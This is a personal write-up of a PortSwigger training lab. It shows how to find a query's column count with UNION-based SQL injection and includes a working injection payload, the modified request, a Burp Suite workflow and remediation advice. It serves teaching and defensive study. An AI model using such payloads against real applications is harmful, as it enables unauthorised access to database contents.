# Lab 07: SQL Injection UNION Attack — Determining the Number of Columns

## Lab Information

| Field | Details |
|---|---|
| Platform | PortSwigger Web Security Academy |
| Vulnerability | SQL Injection |
| Difficulty | Practitioner |
| Attack Technique | UNION-based SQL Injection |
| Lab Status | Solved |
| Tools | Burp Suite Community Edition |
| Lab URL | https://portswigger.net/web-security/sql-injection/union-attacks/lab-determine-number-of-columns |

---

## 1. Objective

The objective of this lab was to exploit a SQL injection vulnerability in the product category filter and determine the number of columns returned by the original SQL query.

This information is important because a successful `UNION SELECT` injection requires the injected query to return the same number of columns as the original query.

## 2. Vulnerability Concept

SQL injection occurs when an application incorporates untrusted user input into an SQL query without properly handling or parameterizing that input.

An attacker may manipulate the input to alter the structure of the original SQL statement.

In this lab, the vulnerable parameter was:

```http
GET /filter?category=Gifts
```

The `category` parameter was vulnerable to SQL injection, allowing me to inject a `UNION SELECT` statement.

### Understanding UNION

The SQL `UNION` operator combines the results of two or more SELECT statements.

For a UNION query to execute successfully:

1. Both SELECT statements must return the same number of columns.
2. Corresponding columns must have compatible data types.

Therefore, determining the number of columns is an important first step when performing UNION-based SQL injection.

## 3. Methodology and Exploitation

### Step 1: Identify the Injection Point

I navigated to the product category filter and selected the Gifts category.

Using Burp Suite Community Edition, I intercepted the HTTP request through Proxy and sent it to Repeater for testing.

Original request:

```http
GET /filter?category=Gifts HTTP/2
```

The `category` parameter was selected as the injection point.

### Step 2: Determine the Number of Columns

I had already confirmed that the original query returned three columns.

To verify this through UNION-based SQL injection, I injected the following payload:

```sql
' UNION SELECT NULL,NULL,NULL--
```

The modified HTTP request was:

```http
GET /filter?category=Gifts' UNION SELECT NULL,NULL,NULL-- HTTP/2
```

**Payload breakdown:**

| Payload component | Explanation |
|---|---|
| `'` | Closes the original string value. |
| `UNION` | Combines the original query results with the injected query results. |
| `SELECT` | Begins the injected SELECT statement. |
| First `NULL` | Represents the first column. |
| Second `NULL` | Represents the second column. |
| Third `NULL` | Represents the third column. |
| `--` | Comments out the remaining part of the original SQL statement. |

### Why NULL Was Used

I used `NULL` because I did not initially know the data types of the original query's columns.

NULL values are useful during UNION testing because they can be compatible with different column data types.

This makes NULL a convenient choice when determining the number of columns without needing to identify their data types first.

### Step 3: Analyse the HTTP Response

After forwarding the modified request and sending it through Repeater, the server returned:

```http
HTTP/2 200 OK
Content-Type: text/html; charset=utf-8
```

The response displayed the injected category value:

```html
<h1>Gifts&apos; UNION SELECT NULL,NULL,NULL--</h1>
```

More importantly, the response contained the following lab status:

```html
<div class='academyLabBanner is-solved'>
```

It also displayed:

```html
<p>Solved</p>
```

And the final confirmation:

```html
<h4>Congratulations, you solved the lab!</h4>
```

**Observation:**

The injected UNION query was accepted, and PortSwigger confirmed successful completion of the lab.

**Conclusion:**

The original SQL query returned three columns.

---

## 4. Burp Suite Workflow

The following workflow was used:

1. Opened the vulnerable lab application.
2. Navigated to the Gifts category.
3. Intercepted the HTTP request using Burp Proxy.
4. Sent the request to Repeater.
5. Modified the category parameter with the UNION payload.
6. Forwarded the intercepted request.
7. Sent the modified request from Repeater.
8. Examined the HTTP response.
9. Confirmed the `is-solved` status and congratulations message.

### Important Burp Suite Observation

Proxy forwarding and Repeater request transmission are separate actions.

Forwarding an intercepted request allows it to continue through the Proxy workflow, while clicking Send in Repeater independently sends the request currently loaded in Repeater.

Understanding this distinction helped me follow the request flow correctly during testing.

---

## 5. Security Impact

If an application is vulnerable to UNION-based SQL injection, an attacker may be able to:

- Retrieve information from other database tables.
- Expose usernames, passwords, and other sensitive information.
- Access internal application data.
- Bypass intended access restrictions.
- Potentially compromise user accounts.

The actual impact depends on the database permissions and the application's query structure.

## 6. Root Cause

The underlying vulnerability is unsafe handling of user-controlled input within an SQL query.

When the application directly incorporates input into an SQL statement, an attacker may be able to terminate the intended value and inject additional SQL syntax.

## 7. Remediation

Developers should implement the following protections:

1. **Parameterized queries:** Use prepared statements to prevent user input from changing SQL query structure.
2. **Input validation:** Validate user input according to expected formats and application requirements.
3. **Least privilege:** Ensure database accounts have only the permissions necessary for their functions.
4. **Secure error handling:** Avoid exposing database errors and internal implementation details.
5. **Security testing:** Include SQL injection testing in application security assessments.

---

## 8. Lessons Learned

This lab strengthened my understanding of:

- Identifying SQL injection points in HTTP requests.
- Understanding the requirements of UNION-based SQL injection.
- Determining the number of columns returned by an SQL query.
- Using NULL values during UNION testing.
- Understanding why both SELECT statements must return the same number of columns.
- Using Burp Proxy and Repeater to modify and test HTTP requests.
- Verifying successful exploitation through actual HTTP response evidence.

### Key Takeaway

Before retrieving information from other database tables using UNION-based SQL injection, the attacker must first determine the number of columns returned by the original query.

A mismatch in column count causes the UNION query to fail.

---

## 9. References

- [PortSwigger: SQL Injection](https://portswigger.net/web-security/sql-injection)
- [PortSwigger: UNION Attacks](https://portswigger.net/web-security/sql-injection/union-attacks)
- [PortSwigger: SQL Injection Cheat Sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)

---

**Final Status: SOLVED**
